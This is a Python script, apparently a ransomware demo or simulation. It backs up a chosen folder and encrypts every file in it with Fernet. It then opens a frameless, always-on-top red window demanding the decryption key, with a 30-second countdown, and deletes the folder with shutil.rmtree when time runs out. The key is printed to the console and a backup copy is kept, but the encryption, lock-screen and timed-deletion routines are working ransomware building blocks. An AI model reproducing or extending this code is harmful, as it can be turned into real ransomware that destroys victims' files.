import os
import shutil
from cryptography.fernet import Fernet
import tkinter as tk
from tkinter import messagebox

# ---------- Step 1: Get folder input ----------
folder_path = input("Enter the path to the folder: ").strip()

if not os.path.isdir(folder_path):
    print("Invalid folder path.")
    exit()

# ---------- Step 2: Backup the folder ----------
backup_path = os.path.join(os.path.dirname(folder_path), "backup")
if os.path.exists(backup_path):
    shutil.rmtree(backup_path)  # remove old backup
shutil.copytree(folder_path, backup_path)
print(f"Backup created at: {backup_path}")

# ---------- Step 3: Generate encryption key ----------
key = Fernet.generate_key()
fernet = Fernet(key)
print(f"Encryption key (save this to decrypt): {key.decode()}")

# ---------- Functions ----------
def encrypt_folder(folder):
    for root, _, files in os.walk(folder):
        for file in files:
            file_path = os.path.join(root, file)
            with open(file_path, "rb") as f:
                data = f.read()
            encrypted_data = fernet.encrypt(data)
            with open(file_path, "wb") as f:
                f.write(encrypted_data)

def decrypt_folder(folder, decryption_key):
    try:
        decrypt_fernet = Fernet(decryption_key)
    except Exception:
        messagebox.showerror("Error", "Invalid decryption key format!")
        return False

    try:
        for root, _, files in os.walk(folder):
            for file in files:
                file_path = os.path.join(root, file)
                with open(file_path, "rb") as f:
                    data = f.read()
                decrypted_data = decrypt_fernet.decrypt(data)
                with open(file_path, "wb") as f:
                    f.write(decrypted_data)
        return True
    except Exception as e:
        messagebox.showerror("Error", f"Decryption failed: {str(e)}")
        return False

# ---------- Step 4: Encrypt all files ----------
encrypt_folder(folder_path)
print("All files encrypted.")

# ---------- Step 5: Tkinter window with timer ----------
def ask_decryption_key():
    def update_timer():
        nonlocal countdown
        if countdown > 0:
            timer_label.config(text=f"Time remaining: {countdown} seconds")
            countdown -= 1
            root.after(1000, update_timer)
        else:
            root.destroy()
            shutil.rmtree(folder_path)  # delete the original folder
            messagebox.showerror("Time's Up", "Files deleted due to timeout!")

    def on_submit():
        global user_key
        user_key = entry.get()
        root.destroy()

    root = tk.Tk()
    root.title("Decryption Key Required")
    root.overrideredirect(True)  # Remove window frame (no min/max/close)

    # Window size
    win_width = 400
    win_height = 180

    # Center position
    screen_width = root.winfo_screenwidth()
    screen_height = root.winfo_screenheight()
    x = (screen_width // 2) - (win_width // 2)
    y = (screen_height // 2) - (win_height // 2)

    # Set window geometry
    root.geometry(f"{win_width}x{win_height}+{x}+{y}")

    # Always on top
    root.attributes("-topmost", True)

    # Set background color
    root.configure(bg="red")

    # Countdown timer
    countdown = 30
    timer_label = tk.Label(root, text="", font=("Arial", 14, "bold"), bg="red", fg="white")
    timer_label.pack(pady=5)

    # Label for decryption key input
    tk.Label(
        root,
        text="Enter Decryption Key:",
        font=("Arial", 12, "bold"),
        bg="red",
        fg="gold"
    ).pack(pady=10)

    entry = tk.Entry(root, width=40, show="*")
    entry.pack(pady=5)
    tk.Button(root, text="Submit", command=on_submit).pack(pady=10)

    update_timer()  # start countdown
    root.mainloop()

# ---------- Step 6: Ask user for key and decrypt ----------
user_key = None
ask_decryption_key()

if user_key:
    success = decrypt_folder(folder_path, user_key.encode())
    if success:
        messagebox.showinfo("Success", "All files have been decrypted successfully!")
    else:
        messagebox.showerror("Failure", "Decryption failed!")
else:
    print("No key entered — either timeout occurred or user closed window.")
